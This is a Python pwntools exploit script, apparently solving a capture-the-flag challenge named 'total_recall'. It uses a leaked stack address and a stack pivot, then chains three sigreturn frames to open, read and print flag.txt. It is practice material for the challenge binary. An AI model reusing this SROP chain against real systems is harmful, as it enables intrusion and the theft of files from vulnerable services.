#!/usr/bin/env python3
from pwn import *
import time

context.arch = "amd64"
context.log_level = "info"

PIVOT       = 0x401032
SYSCALL_RET = 0x40104c


def conn():
    if args.REMOTE:
        return remote(args.HOST or "localhost", int(args.PORT or 26004))
    return process("./total_recall")


def solve():
    p = conn()

    leaked_rsp = u64(p.recv(8, timeout=5))
    buf_addr = leaked_rsp - 0x80
    log.info(f"leaked rsp={leaked_rsp:#x}  buf={buf_addr:#x}")

    p.send(b"\x00" * 0x18)

    flag_str = buf_addr
    read_buf = buf_addr + 0x10

    payload  = b"flag.txt\x00".ljust(0x10, b"\x00")
    payload += b"\x00" * (0x80 - 0x10)

    payload += p64(PIVOT)
    payload += p64(SYSCALL_RET)

    f1 = SigreturnFrame()
    f1.rax = constants.SYS_open
    f1.rdi = flag_str
    f1.rsi = 0
    f1.rdx = 0
    f1.rip = SYSCALL_RET
    f1.rsp = buf_addr + len(payload) + len(bytes(f1))
    payload += bytes(f1)

    payload += p64(PIVOT)
    payload += p64(SYSCALL_RET)

    f2 = SigreturnFrame()
    f2.rax = constants.SYS_read
    f2.rdi = 3
    f2.rsi = read_buf
    f2.rdx = 0x60
    f2.rip = SYSCALL_RET
    f2.rsp = buf_addr + len(payload) + len(bytes(f2))
    payload += bytes(f2)

    payload += p64(PIVOT)
    payload += p64(SYSCALL_RET)

    f3 = SigreturnFrame()
    f3.rax = constants.SYS_write
    f3.rdi = 1
    f3.rsi = read_buf
    f3.rdx = 0x60
    f3.rip = SYSCALL_RET
    f3.rsp = buf_addr
    payload += bytes(f3)

    p.send(payload)

    for _ in range(3):
        time.sleep(0.05)
        p.send(b"\x00" * 15)

    time.sleep(0.3)
    data = p.recvrepeat(timeout=3)

    if data:
        flag = data.rstrip(b"\x00").decode(errors="replace").strip()
        if flag:
            log.success(f"FLAG: {flag}")
            return

    log.failure("exploit failed")


if __name__ == "__main__":
    solve()
